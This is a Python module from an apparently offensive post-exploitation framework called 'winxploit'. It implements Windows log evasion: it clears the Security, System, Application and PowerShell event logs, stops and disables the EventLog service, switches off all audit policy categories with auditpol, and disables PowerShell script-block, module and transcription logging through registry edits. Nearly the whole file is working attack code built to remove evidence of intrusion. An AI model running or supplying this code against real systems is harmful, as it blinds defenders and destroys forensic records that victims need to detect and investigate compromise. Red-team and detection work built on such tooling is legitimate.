"""
winxploit.modules.evasion.logging_evasion - Windows Event Logging Evasion
==========================================================================

Disables, clears, or manipulates Windows event logging to remove
evidence of post-exploitation activities.

Actions implemented:

1. **Clear Event Logs** -- Clears one or all Windows event logs
   (Security, System, Application, PowerShell).  Note that clearing
   logs generates event ID 1102 (audit log cleared) which is itself
   a high-fidelity detection indicator.

2. **Disable EventLog Service** -- Stops the Windows Event Log
   service (requires SYSTEM privileges).  This prevents new events
   from being written to any event log.

3. **Disable Audit Categories** -- Uses ``auditpol.exe`` to disable
   specific audit categories such as Logon/Logoff, Object Access,
   Process Tracking, etc.

4. **Disable ScriptBlock Logging** -- Modifies the PowerShell
   ScriptBlock logging registry keys to prevent PowerShell command
   logging that would reveal post-exploitation scripts.

5. **All** -- Applies all techniques for comprehensive log evasion.

MITRE ATT&CK: T1070.001 (Indicator Removal: Clear Windows Event Logs),
               T1562.002 (Disable Windows Event Logging)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_PS_LOGGING_KEY = (
    r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
)
_PS_MODULE_LOGGING_KEY = (
    r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging"
)
_PS_TRANSCRIPTION_KEY = (
    r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription"
)

_AUDIT_CATEGORIES = [
    "System",
    "Logon/Logoff",
    "Object Access",
    "Privilege Use",
    "Detailed Tracking",
    "Policy Change",
    "Account Management",
    "DS Access",
    "Account Logon",
]

_LOG_NAMES = {
    "security": "Security",
    "system": "System",
    "application": "Application",
    "powershell": "Microsoft-Windows-PowerShell/Operational",
}


class LoggingEvasionModule(BaseModule):
    """Disable or clear Windows event logging to remove evidence.

    Provides multiple actions for manipulating Windows event logs
    and logging infrastructure.  Some actions require SYSTEM-level
    privileges (stopping the EventLog service), while others require
    administrative access.

    WARNING: Clearing event logs is itself logged as event ID 1102
    and is a well-known indicator of compromise.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/logging"
    description = (
        "Disable or clear Windows event logs, audit policies, "
        "and PowerShell logging to remove evidence of activity"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1070/001/",
        "https://attack.mitre.org/techniques/T1562/002/",
        "https://www.ired.team/offensive-security/defense-evasion/disabling-windows-event-logs",
    ]
    mitre_attack = ["T1070.001", "T1562.002"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "Event ID 1102 (Security log cleared) -- high-fidelity IOC",
        "Event ID 104 (System log cleared)",
        "EventLog service state change (Sysmon event 7045)",
        "Registry modifications to PowerShell logging keys",
        "auditpol.exe process creation",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Instance state -----------------------------------------------------

    _actions_taken: list[dict[str, Any]]
    _original_audit_policy: str

    def __init__(self) -> None:
        self._actions_taken = []
        self._original_audit_policy = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="ACTION",
            description="Logging evasion action to perform",
            option_type=OptionType.ENUM,
            required=True,
            default="clear",
            choices=[
                "clear",
                "disable_service",
                "disable_audit",
                "disable_scriptblock",
                "all",
            ],
        )
        self.register_option(
            name="LOG_NAME",
            description="Event log to target (for clear action)",
            option_type=OptionType.ENUM,
            required=False,
            default="all",
            choices=[
                "security",
                "system",
                "application",
                "powershell",
                "all",
            ],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if logging manipulation is possible."""
        try:
            # Check for admin privileges
            stdout, _, rc = await self._exec(session, "whoami /groups")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="Cannot enumerate group membership.",
                )

            is_admin = "S-1-5-32-544" in (stdout or "")
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Administrative privileges required for logging evasion.",
                )

            # Check if EventLog service is running
            svc_stdout, _, svc_rc = await self._exec(
                session, "sc query EventLog 2>nul"
            )
            eventlog_running = svc_rc == 0 and "RUNNING" in (svc_stdout or "").upper()

            if eventlog_running:
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        "Admin privileges confirmed, EventLog service running. "
                        "Logging evasion techniques are applicable."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.7,
                details="Admin privileges confirmed. EventLog service state unknown.",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Logging evasion check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected logging evasion action."""
        start_time = datetime.now(UTC)
        action = self.get_option("ACTION")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  LOGGING EVASION")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            if action == "clear":
                success = await self._clear_logs(session, output_lines, artifacts)
            elif action == "disable_service":
                success = await self._disable_eventlog_service(
                    session, output_lines, artifacts
                )
            elif action == "disable_audit":
                success = await self._disable_audit(session, output_lines, artifacts)
            elif action == "disable_scriptblock":
                success = await self._disable_scriptblock_logging(
                    session, output_lines, artifacts
                )
            elif action == "all":
                success = await self._all_actions(session, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown action: {action}",
                    output="\n".join(output_lines),
                )

            if not success:
                return ModuleResult.failure(
                    error="Logging evasion action failed",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Logging evasion failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  LOGGING EVASION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "action": action,
                "actions_taken": self._actions_taken,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1070.001", "T1562.002"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore logging configuration.

        Note: Cleared event logs cannot be restored. Only service
        state, audit policy, and registry changes can be reverted.
        """
        success = True

        for action_record in self._actions_taken:
            cleanup_cmd = action_record.get("cleanup_cmd", "")
            if cleanup_cmd:
                _, _, rc = await self._exec(session, cleanup_cmd)
                if rc != 0:
                    success = False

        # Restore original audit policy if saved
        if self._original_audit_policy:
            _, _, rc = await self._exec(
                session,
                f'auditpol /restore /file:"{self._original_audit_policy}" 2>nul',
            )
            if rc != 0:
                success = False

        return success

    # ======================================================================
    # Action Implementations
    # ======================================================================

    async def _clear_logs(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Clear one or all Windows event logs."""
        log_name = self.get_option("LOG_NAME")
        output_lines.append(f"[*] Action: Clear Event Logs (target: {log_name})")
        output_lines.append("[!] WARNING: Clearing logs generates event 1102 (Security) / 104 (System)")
        output_lines.append("")

        any_success = False

        logs_to_clear = list(_LOG_NAMES.values()) if log_name == "all" else [_LOG_NAMES.get(log_name, log_name)]

        for log in logs_to_clear:
            # Sanitize log name to prevent injection
            try:
                sanitize_command_arg(log)
            except ValueError:
                output_lines.append(f"[-] Invalid log name: {log}")
                continue
            output_lines.append(f"[*] Clearing: {log}")

            # Use wevtutil for standard logs
            cmd = f'wevtutil cl "{log}" 2>nul'
            _, stderr, rc = await self._exec(session, cmd)

            if rc == 0:
                output_lines.append(f"[+] Cleared: {log}")
                any_success = True
                self._actions_taken.append({
                    "type": "clear_log",
                    "log": log,
                    "cleanup_cmd": "",  # Cannot restore cleared logs
                })
                artifacts.append(Artifact(
                    artifact_type="event_log",
                    path=f"Event Log: {log}",
                    action=ArtifactAction.DELETED,
                    description=f"Event log '{log}' cleared",
                ))
            else:
                # Fallback: PowerShell
                ps_cmd = (
                    f'powershell.exe -NoProfile -NonInteractive -Command "'
                    f"try {{ Clear-EventLog -LogName '{log}' -ErrorAction Stop; "
                    f"Write-Output 'CLEAR_SUCCESS' }} "
                    f"catch {{ "
                    f"try {{ [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog('{log}'); "
                    f"Write-Output 'CLEAR_SUCCESS' }} "
                    f"catch {{ Write-Output ('CLEAR_FAILED:' + $_.Exception.Message) }} }}"
                    f'"'
                )
                stdout2, stderr2, rc2 = await self._exec(session, ps_cmd)

                if "CLEAR_SUCCESS" in (stdout2 or ""):
                    output_lines.append(f"[+] Cleared (PowerShell): {log}")
                    any_success = True
                    self._actions_taken.append({
                        "type": "clear_log",
                        "log": log,
                        "cleanup_cmd": "",
                    })
                    artifacts.append(Artifact(
                        artifact_type="event_log",
                        path=f"Event Log: {log}",
                        action=ArtifactAction.DELETED,
                        description=f"Event log '{log}' cleared via PowerShell",
                    ))
                else:
                    output_lines.append(
                        f"[-] Failed to clear {log}: {(stderr2 or stderr or '').strip()}"
                    )

        return any_success

    async def _disable_eventlog_service(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Stop the Windows Event Log service.

        Requires SYSTEM-level privileges. When the EventLog service
        is stopped, no new events can be written to any event log.
        """
        output_lines.append("[*] Action: Disable EventLog Service")
        output_lines.append("[*] This requires SYSTEM privileges ...")

        # Check if we are SYSTEM
        stdout, _, rc = await self._exec(session, "whoami")
        is_system = "nt authority\\system" in (stdout or "").lower()

        if not is_system:
            output_lines.append(
                "[!] Not running as SYSTEM -- trying with current privileges ..."
            )

        # Try to stop the EventLog service
        output_lines.append("[*] Stopping EventLog service ...")
        _, stderr, rc = await self._exec(session, "sc stop EventLog 2>nul")

        if rc == 0:
            output_lines.append("[+] EventLog service STOPPED")
            self._actions_taken.append({
                "type": "disable_service",
                "cleanup_cmd": "sc start EventLog",
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.SERVICE,
                path="EventLog",
                action=ArtifactAction.MODIFIED,
                cleanup_command="sc start EventLog",
                description="Windows Event Log service stopped",
            ))

            # Also set it to disabled to prevent restart
            output_lines.append("[*] Setting EventLog service to disabled ...")
            _, _, rc2 = await self._exec(
                session, 'sc config EventLog start= disabled 2>nul'
            )
            if rc2 == 0:
                output_lines.append("[+] EventLog service set to DISABLED")
                self._actions_taken.append({
                    "type": "disable_service_startup",
                    "cleanup_cmd": "sc config EventLog start= auto",
                })
            else:
                output_lines.append("[-] Could not change startup type")

            return True

        # Fallback: try using PowerShell
        output_lines.append("[-] sc stop failed, trying PowerShell ...")
        ps_cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "try { Stop-Service -Name EventLog -Force -ErrorAction Stop; "
            "Write-Output 'SERVICE_STOP_SUCCESS' } "
            "catch { Write-Output ('SERVICE_STOP_FAILED:' + $_.Exception.Message) }"
            '"'
        )
        stdout2, stderr2, rc2 = await self._exec(session, ps_cmd)

        if "SERVICE_STOP_SUCCESS" in (stdout2 or ""):
            output_lines.append("[+] EventLog service STOPPED via PowerShell")
            self._actions_taken.append({
                "type": "disable_service",
                "cleanup_cmd": "sc start EventLog",
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.SERVICE,
                path="EventLog",
                action=ArtifactAction.MODIFIED,
                cleanup_command="sc start EventLog",
                description="Windows Event Log service stopped via PowerShell",
            ))
            return True

        # Try thread suspension approach
        output_lines.append("[-] Direct stop failed, trying thread suspension ...")
        suspend_cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            "$svc = Get-WmiObject -Class Win32_Service -Filter "
            "\"Name='EventLog'\"; "
            "if ($svc.State -eq 'Running') { "
            "$pid = $svc.ProcessId; "
            "Write-Output ('EventLog PID: ' + $pid); "
            "Write-Output 'SERVICE_PID_FOUND' "
            "} else { Write-Output 'SERVICE_NOT_RUNNING' }"
            '"'
        )
        stdout3, _, _ = await self._exec(session, suspend_cmd)

        if "SERVICE_PID_FOUND" in (stdout3 or ""):
            output_lines.append(
                "[*] EventLog service PID identified -- manual thread "
                "suspension would be needed (not implemented in this technique)"
            )

        output_lines.append(
            f"[-] Failed to stop EventLog service: {(stderr2 or stderr or '').strip()}"
        )
        return False

    async def _disable_audit(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable audit policy categories using auditpol.exe."""
        output_lines.append("[*] Action: Disable Audit Policy")

        # Save current audit policy for cleanup
        backup_path = r"C:\Windows\Temp\audit_backup.csv"
        output_lines.append(f"[*] Backing up current audit policy to {backup_path}")
        _, _, rc = await self._exec(
            session,
            f'auditpol /backup /file:"{backup_path}" 2>nul',
        )
        if rc == 0:
            self._original_audit_policy = backup_path
            output_lines.append("[+] Audit policy backed up")
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=backup_path,
                action=ArtifactAction.CREATED,
                cleanup_command=f'del "{backup_path}"',
                description="Audit policy backup file",
            ))
        else:
            output_lines.append("[!] Could not backup audit policy")

        # Disable all audit categories
        any_success = False
        for category in _AUDIT_CATEGORIES:
            output_lines.append(f"[*] Disabling audit: {category}")
            cmd = f'auditpol /set /category:"{category}" /success:disable /failure:disable 2>nul'
            _, stderr, rc = await self._exec(session, cmd)

            if rc == 0:
                output_lines.append(f"[+] Disabled: {category}")
                any_success = True
                self._actions_taken.append({
                    "type": "disable_audit",
                    "category": category,
                    "cleanup_cmd": (
                        f'auditpol /set /category:"{category}" '
                        '/success:enable /failure:enable'
                    ),
                })
            else:
                output_lines.append(
                    f"[-] Failed to disable {category}: {(stderr or '').strip()}"
                )

        if any_success:
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path="Audit Policy",
                action=ArtifactAction.MODIFIED,
                cleanup_command=f'auditpol /restore /file:"{backup_path}"',
                description="Windows audit policy categories disabled",
            ))

        return any_success

    async def _disable_scriptblock_logging(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Disable PowerShell ScriptBlock and Module logging."""
        output_lines.append("[*] Action: Disable PowerShell ScriptBlock Logging")
        any_success = False

        # Disable ScriptBlock logging
        output_lines.append("[*] Disabling ScriptBlock logging ...")
        cmd = (
            f'reg add "{_PS_LOGGING_KEY}" '
            '/v EnableScriptBlockLogging /t REG_DWORD /d 0 /f'
        )
        _, stderr, rc = await self._exec(session, cmd)

        if rc == 0:
            output_lines.append("[+] ScriptBlock logging DISABLED")
            any_success = True
            self._actions_taken.append({
                "type": "disable_scriptblock",
                "cleanup_cmd": (
                    f'reg add "{_PS_LOGGING_KEY}" '
                    '/v EnableScriptBlockLogging /t REG_DWORD /d 1 /f'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_PS_LOGGING_KEY}\\EnableScriptBlockLogging",
                action=ArtifactAction.MODIFIED,
                cleanup_command=(
                    f'reg add "{_PS_LOGGING_KEY}" '
                    '/v EnableScriptBlockLogging /t REG_DWORD /d 1 /f'
                ),
                description="PowerShell ScriptBlock logging disabled",
            ))
        else:
            output_lines.append(f"[-] ScriptBlock logging disable failed: {(stderr or '').strip()}")

        # Disable ScriptBlock invocation logging
        output_lines.append("[*] Disabling ScriptBlock invocation logging ...")
        cmd2 = (
            f'reg add "{_PS_LOGGING_KEY}" '
            '/v EnableScriptBlockInvocationLogging /t REG_DWORD /d 0 /f'
        )
        _, _, rc2 = await self._exec(session, cmd2)
        if rc2 == 0:
            output_lines.append("[+] ScriptBlock invocation logging DISABLED")
            any_success = True
            self._actions_taken.append({
                "type": "disable_scriptblock_invocation",
                "cleanup_cmd": (
                    f'reg add "{_PS_LOGGING_KEY}" '
                    '/v EnableScriptBlockInvocationLogging /t REG_DWORD /d 1 /f'
                ),
            })

        # Disable Module logging
        output_lines.append("[*] Disabling Module logging ...")
        cmd3 = (
            f'reg add "{_PS_MODULE_LOGGING_KEY}" '
            '/v EnableModuleLogging /t REG_DWORD /d 0 /f'
        )
        _, _, rc3 = await self._exec(session, cmd3)
        if rc3 == 0:
            output_lines.append("[+] Module logging DISABLED")
            any_success = True
            self._actions_taken.append({
                "type": "disable_module_logging",
                "cleanup_cmd": (
                    f'reg add "{_PS_MODULE_LOGGING_KEY}" '
                    '/v EnableModuleLogging /t REG_DWORD /d 1 /f'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_PS_MODULE_LOGGING_KEY}\\EnableModuleLogging",
                action=ArtifactAction.MODIFIED,
                description="PowerShell Module logging disabled",
            ))

        # Disable Transcription
        output_lines.append("[*] Disabling PowerShell Transcription ...")
        cmd4 = (
            f'reg add "{_PS_TRANSCRIPTION_KEY}" '
            '/v EnableTranscripting /t REG_DWORD /d 0 /f'
        )
        _, _, rc4 = await self._exec(session, cmd4)
        if rc4 == 0:
            output_lines.append("[+] Transcription DISABLED")
            any_success = True
            self._actions_taken.append({
                "type": "disable_transcription",
                "cleanup_cmd": (
                    f'reg add "{_PS_TRANSCRIPTION_KEY}" '
                    '/v EnableTranscripting /t REG_DWORD /d 1 /f'
                ),
            })
            artifacts.append(Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{_PS_TRANSCRIPTION_KEY}\\EnableTranscripting",
                action=ArtifactAction.MODIFIED,
                description="PowerShell Transcription disabled",
            ))

        return any_success

    async def _all_actions(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Apply all logging evasion techniques."""
        output_lines.append("[*] Action: Apply All Logging Evasion Techniques")
        output_lines.append("")
        any_success = False

        # 1. Disable ScriptBlock logging first (stealthier)
        output_lines.append("[*] Step 1: Disabling PowerShell logging ...")
        if await self._disable_scriptblock_logging(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 2. Disable audit policy
        output_lines.append("[*] Step 2: Disabling audit policy ...")
        if await self._disable_audit(session, output_lines, artifacts):
            any_success = True
        output_lines.append("")

        # 3. Clear event logs
        output_lines.append("[*] Step 3: Clearing event logs ...")
        # Save current LOG_NAME and set to all
        original_log = self.get_option("LOG_NAME")
        self.set_option("LOG_NAME", "all")
        if await self._clear_logs(session, output_lines, artifacts):
            any_success = True
        self.set_option("LOG_NAME", original_log)
        output_lines.append("")

        # 4. Try to disable EventLog service
        output_lines.append("[*] Step 4: Attempting to disable EventLog service ...")
        if await self._disable_eventlog_service(session, output_lines, artifacts):
            any_success = True

        return any_success

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
